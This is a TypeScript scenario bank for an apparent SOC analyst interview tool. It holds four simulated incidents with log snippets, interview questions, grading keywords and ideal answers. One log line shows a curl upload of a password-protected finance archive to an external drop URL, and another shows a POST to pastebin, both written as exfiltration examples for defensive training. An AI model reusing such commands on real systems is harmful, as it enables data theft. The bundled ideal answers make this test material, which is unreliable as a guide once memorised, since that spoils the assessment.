// ShadowXLab Interview Ecology — Scenario Bank

import { UserLevel } from './questionBank';

export interface Scenario {
  id: string;
  title: string;
  level: UserLevel[];
  category: string;
  difficulty: number;
  briefing: string;
  logSnippets: string[];
  questions: {
    prompt: string;
    keywords: string[];
    idealAnswer: string;
  }[];
}

export const scenarioBank: Scenario[] = [
  {
    id: 'sc-brute-force', title: 'Brute-Force Attack on VPN Gateway', level: ['L1', 'L2'], category: 'SOC', difficulty: 3,
    briefing: 'The SIEM generated 847 failed authentication alerts from a single external IP (185.220.101.42) targeting the corporate VPN gateway over the last 15 minutes. The source IP is flagged on AbuseIPDB with 98% confidence. One successful login was recorded for user "j.martinez" at 14:23 UTC.',
    logSnippets: [
      '14:08:12 | VPN-GW | AUTH_FAIL | src=185.220.101.42 | user=admin | attempts=142',
      '14:12:45 | VPN-GW | AUTH_FAIL | src=185.220.101.42 | user=j.martinez | attempts=89',
      '14:23:01 | VPN-GW | AUTH_SUCCESS | src=185.220.101.42 | user=j.martinez | MFA=bypassed',
      '14:23:15 | AD | LOGON | user=j.martinez | src=10.0.45.12 | type=interactive',
      '14:24:02 | Proxy | CONNECT | src=10.0.45.12 | dst=pastebin.com | method=POST',
    ],
    questions: [
      { prompt: 'What is happening here?', keywords: ['brute force', 'credential stuffing', 'vpn', 'successful login', 'mfa bypass'],
        idealAnswer: 'This is a brute-force/credential stuffing attack against the VPN gateway. After 800+ failed attempts, the attacker successfully authenticated as j.martinez with MFA bypassed — indicating either a compromised MFA token, a phishing attack that captured the session, or an MFA configuration weakness.' },
      { prompt: 'What will you investigate next?', keywords: ['mfa', 'j.martinez', 'lateral', 'pastebin', 'geo', 'session'],
        idealAnswer: 'Verify j.martinez\'s MFA status (was it disabled? token stolen?). Check the user\'s normal login location vs. attacker IP geolocation. Investigate the immediate internal activity — the connection to pastebin.com via POST suggests data exfiltration. Check AD for any privilege changes, and look for lateral movement from 10.0.45.12.' },
      { prompt: 'What immediate actions do you take?', keywords: ['disable', 'block', 'isolate', 'reset', 'contain', 'escalate'],
        idealAnswer: 'Immediately: disable j.martinez account, block 185.220.101.42 at perimeter, isolate 10.0.45.12 from network, terminate active VPN sessions. Then: reset credentials, force MFA re-enrollment, capture forensic image of 10.0.45.12, preserve VPN logs, and escalate to L2/IR with all evidence.' },
    ],
  },
  {
    id: 'sc-exfil', title: 'Suspicious Outbound Data Transfer', level: ['L2', 'L3'], category: 'SOC', difficulty: 6,
    briefing: 'The DLP system flagged an unusual outbound transfer: 4.2 GB of data uploaded to an external cloud storage endpoint (https://storage.cloudmatrix[.]io/drop/x8k2) from an internal finance workstation (WS-FIN-042) during non-business hours (02:14 AM). The user account "a.chen" is a Finance Analyst. No cloud storage tools are approved for the finance department.',
    logSnippets: [
      '02:14:22 | DLP | ALERT | src=WS-FIN-042 | user=a.chen | dst=storage.cloudmatrix.io | size=4.2GB | protocol=HTTPS',
      '02:10:01 | EDR | PROCESS | host=WS-FIN-042 | proc=7z.exe | args="a -pSecure123 Q:\\finance\\Q4-reports.7z Q:\\finance\\*"',
      '02:12:45 | EDR | PROCESS | host=WS-FIN-042 | proc=curl.exe | args="--upload-file Q:\\finance\\Q4-reports.7z https://storage.cloudmatrix.io/drop/x8k2"',
      '01:55:12 | AD | LOGON | user=a.chen | src=10.0.22.42 | type=interactive | unusual_hours=true',
      '02:15:01 | Proxy | DNS | query=storage.cloudmatrix.io | response=45.33.22.1 | category=uncategorized',
    ],
    questions: [
      { prompt: 'Analyze this situation. What is your assessment?', keywords: ['exfiltration', 'insider', 'compressed', 'password protected', 'non-business hours', 'unapproved'],
        idealAnswer: 'This indicates data exfiltration — likely insider threat or compromised account. Key indicators: 1) Non-business hours activity, 2) Use of 7z with password protection to evade DLP content inspection, 3) Upload via curl to an unapproved, uncategorized external domain, 4) The target data is financial reports. The sophistication (password-protected archive + curl) suggests either a technically capable insider or a threat actor with hands-on-keyboard access.' },
      { prompt: 'What is your investigation priority?', keywords: ['account compromise', 'insider', 'content', 'lateral', 'historical', 'mfa'],
        idealAnswer: 'Priority 1: Determine if a.chen is the actual actor or if the account is compromised (check login patterns, MFA, impossible travel). Priority 2: Assess data sensitivity — what was in Q4-reports. Priority 3: Search for historical similar patterns (has this user/workstation done this before?). Priority 4: Check if cloudmatrix.io is associated with known threat actors. Priority 5: Look for any lateral movement or privilege escalation preceding this event.' },
      { prompt: 'What is the business impact and what do you recommend?', keywords: ['financial data', 'regulatory', 'breach notification', 'containment', 'legal', 'hr'],
        idealAnswer: 'Business impact: potential exposure of confidential financial data (Q4 reports), which may trigger regulatory obligations (SOX, data protection laws). Recommendations: immediate containment (disable account, isolate workstation), engage legal and HR, preserve all evidence for forensic analysis, determine if this requires breach notification, block the external domain enterprise-wide, and review DLP policies to detect password-protected archives in transit.' },
    ],
  },
  {
    id: 'sc-blockchain', title: 'Blockchain Wallet Anomaly', level: ['L2', 'L3'], category: 'Blockchain', difficulty: 5,
    briefing: 'Your exchange\'s monitoring system detected unusual activity: a hot wallet holding 450 ETH initiated 23 micro-transactions (0.001 ETH each) to previously unseen addresses within 3 minutes. This was followed by a single large transfer of 389 ETH to a mixing service (Tornado Cash). The hot wallet\'s private key access is managed by an HSM with 3-of-5 multisig.',
    logSnippets: [
      'Block 18,442,901 | TX 0xa3f2... | From: HotWallet-1 | To: 0xdead...1234 | Value: 0.001 ETH | Gas: 21000',
      'Block 18,442,901 | TX 0xb7c1... | From: HotWallet-1 | To: 0xbeef...5678 | Value: 0.001 ETH | Gas: 21000',
      '... (23 similar micro-transactions in 3 minutes)',
      'Block 18,442,908 | TX 0xf1e9... | From: HotWallet-1 | To: TornadoCash_100 | Value: 389 ETH | Gas: 150000',
      'HSM Log | 03:12:01 | Signing request approved | Signers: key_2, key_4, key_5 | IP: 10.0.1.15',
    ],
    questions: [
      { prompt: 'What is happening?', keywords: ['micro-transaction', 'test', 'mixing', 'tornado', 'multisig compromise', 'insider'],
        idealAnswer: 'This is a theft pattern: the micro-transactions are "dust testing" — verifying that the wallet is accessible and transactions are going through before the main theft. The 389 ETH transfer to Tornado Cash (a mixing service) is an attempt to launder the stolen funds. The fact that 3-of-5 multisig was used means either 3 key holders are compromised/colluding, or the HSM itself was compromised.' },
      { prompt: 'How do you investigate the multisig compromise?', keywords: ['hsm', 'key holders', 'insider', 'ip', 'access logs', 'compromise'],
        idealAnswer: 'Check HSM access logs for all 5 key holders — specifically key_2, key_4, key_5 who signed. Verify the signing IP (10.0.1.15) belongs to an authorized workstation. Check if key holders were online/in-office at 03:12 AM. Review if any key holder had their credentials compromised (phishing, malware). Audit the HSM firmware and configuration for tampering. Consider insider threat — 3 colluding key holders would bypass all controls.' },
      { prompt: 'What is your immediate response plan?', keywords: ['freeze', 'remaining', 'law enforcement', 'trace', 'cold wallet', 'disclosure'],
        idealAnswer: 'Immediate: freeze remaining ETH (61 ETH still in hot wallet) by moving to a cold wallet with new keys. Rotate all HSM keys. Alert law enforcement and engage a blockchain forensics firm to trace the Tornado Cash transactions. Notify affected stakeholders per regulatory requirements. Implement emergency withdrawal freeze across the exchange. Begin internal investigation of the 3 signing key holders.' },
    ],
  },
  {
    id: 'sc-ransomware', title: 'Active Ransomware Deployment', level: ['L3', 'IR'], category: 'SOC', difficulty: 8,
    briefing: 'At 03:47 AM, the EDR triggered critical alerts: 14 file servers across 3 departments simultaneously began mass file encryption (.locked extension). The encryption is using AES-256, spreading via SMB. A ransom note appeared demanding 50 BTC. The attacker has been inside the network for an estimated 12 days based on initial access via a compromised VPN credential.',
    logSnippets: [
      '03:47:01 | EDR | CRITICAL | host=FS-HR-01 | proc=svchost.exe | behavior=mass_file_encryption | ext=.locked',
      '03:47:02 | EDR | CRITICAL | host=FS-FIN-01 | proc=rundll32.exe | behavior=mass_file_encryption | ext=.locked',
      '03:47:01 | FW | SMB | src=10.0.5.99 | dst=10.0.10.0/24 | port=445 | connections=47 | rate=anomalous',
      '03:35:00 | AD | GROUP_MODIFY | actor=svc_backup | action=added to Domain Admins | src=10.0.5.99',
      'Day -12 | VPN | AUTH | user=r.thompson | src=91.234.xx.xx | geo=unexpected | MFA=valid',
    ],
    questions: [
      { prompt: 'Assess the situation and provide your initial analysis.', keywords: ['ransomware', 'lateral', 'domain admin', 'dwell time', 'vpn compromise', 'smb propagation'],
        idealAnswer: 'This is an active ransomware attack with a 12-day dwell time. The attacker gained initial access via compromised VPN credentials (r.thompson), moved laterally over 12 days, escalated to Domain Admin (via svc_backup account compromise), and is now executing the encryption phase across file servers via SMB. The simultaneous encryption across 14 servers indicates pre-staged deployment — the attacker placed the payload on all targets before triggering simultaneously.' },
      { prompt: 'What is your containment strategy?', keywords: ['isolate', 'smb block', 'ad', 'credential', 'backup', 'network segment'],
        idealAnswer: 'Tier 1 (seconds): Block SMB (port 445) at network switches to stop propagation. Isolate 10.0.5.99 (command server). Tier 2 (minutes): Disable svc_backup and r.thompson accounts, reset KRBTGT twice, isolate affected segments. Tier 3 (hours): Verify backup integrity (offline/air-gapped backups — attacker may have compromised backups during 12-day dwell time). Shutdown unaffected critical servers preventively. Do NOT shut down encrypted servers — preserve memory for forensics.' },
      { prompt: 'Outline your 48-hour incident response plan.', keywords: ['forensic', 'communication', 'legal', 'recovery', 'root cause', 'regulatory', 'lessons learned'],
        idealAnswer: 'Hours 0-4: Contain (as above), preserve evidence, activate IR team, notify CISO and legal. Hours 4-12: Forensic analysis — trace attacker\'s 12-day activity, identify all compromised systems, determine data exfiltration (double extortion?). Hours 12-24: Begin recovery from verified clean backups, rebuild domain controllers if compromised, implement emergency monitoring. Hours 24-48: Restore critical services, regulatory notification assessment, stakeholder communication. Post-incident: full root cause analysis, VPN security review, detection gap analysis, lessons learned.' },
    ],
  },
];

export const getScenarioForLevel = (level: UserLevel): Scenario[] => {
  return scenarioBank.filter(s => s.level.includes(level));
};
